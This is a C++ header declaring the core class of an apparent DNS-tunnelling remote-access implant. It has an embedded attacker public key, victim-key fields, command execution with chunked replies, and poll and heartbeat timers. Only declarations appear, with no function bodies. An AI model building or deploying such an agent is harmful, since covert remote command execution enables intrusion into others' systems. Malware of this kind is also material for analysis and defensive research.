#pragma once

#include <chrono>
#include <cstdint>
#include <random>
#include <string>
#include <thread>
#include <unordered_map>
#include <vector>

#include "CommandExecutor.hpp"
#include "CompressionEngine.hpp"
#include "CryptoCore.hpp"
#include "CvcCodec.hpp"
#include "DnsBuilder.hpp"
#include "Fragmentation.hpp"
#include "NetworkManager.hpp"
#include "Utils.hpp"

#undef min
#undef max

enum class AgentState { Handshaking = 0, Idle, WaitingAck };

struct AgentConfig {
  std::string serverIp;
  uint16_t serverPort;
  std::string attackerPublicKeyStr;
  int chunkSize;

  int pollIntervalIdle;
  int pollIntervalFast;
  int heartbeatInterval;

  int maxAckRetries;
  int maxHsRetries;
};

class AgentCore {
public:
  static const inline std::string DEFAULT_ATTACKER_PUBKEY =
      "-----BEGIN PUBLIC KEY-----\n"
      "MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEUnWlQdwMyM3H+bJdfJGRGAY/pfkD\n"
      "byS6+yVLuZj8YtvOsRb6mQyXBUUdvckfTDh5jdudZT9pMGJgWMhNPXlQ+w==\n"
      "-----END PUBLIC KEY-----";

  static constexpr int DEFAULT_CHUNK_SIZE = 13;
  static const inline std::string DEFAULT_SERVER_IP = "127.0.0.1";
  static constexpr uint16_t DEFAULT_SERVER_PORT = 27381;

  static constexpr int DEFAULT_POLL_INTERVAL_IDLE = 3;
  static constexpr int DEFAULT_POLL_INTERVAL_FAST = 1;
  static constexpr int DEFAULT_HEARTBEAT_INTERVAL = 60;

  static constexpr int MAX_ACK_RETRIES_LIMIT = 40;
  static constexpr int MAX_HS_RETRIES_LIMIT = 10;

  explicit AgentCore(const AgentConfig &config);
  ~AgentCore() = default;

  AgentCore(const AgentCore &) = delete;
  AgentCore &operator=(const AgentCore &) = delete;

  void Run();

private:
  void ProcessIncomingPacket(const std::vector<uint8_t> &packetBytes);
  void HandleHandshakeResponse(const std::vector<uint8_t> &payload);
  void HandleCommandResponse(const std::vector<uint8_t> &payload);

  void ExecuteAndRespond(const std::string &commandStr);
  void ResendChunks(const std::string &missingIndexesStr);

  void PerformHandshake();
  void SendPoll();
  void SendHeartbeat();
  bool SendMessageComplete(const std::vector<uint8_t> &messageBytes);
  void SendSingleFragment(const std::vector<uint8_t> &fragBytes);

  std::vector<uint8_t>
  ExtractTxtPayload(const std::vector<uint8_t> &dnsResponseBytes);

  AgentState m_currentState;

  AgentConfig m_config;
  NetworkManager m_network;

  std::string m_currentSessionKey;
  std::string m_victimEphPrivKey;
  std::string m_targetPubKey;

  std::unordered_map<uint16_t, std::vector<uint8_t>> m_sentChunks;

  using TimePoint = std::chrono::steady_clock::time_point;
  TimePoint m_lastPollTime;
  TimePoint m_lastHeartbeatTime;
  TimePoint m_handshakeSentTime;

  bool m_handshakeInFlight = false;
  int m_ackRetries;
  int m_hsPollCount;
};
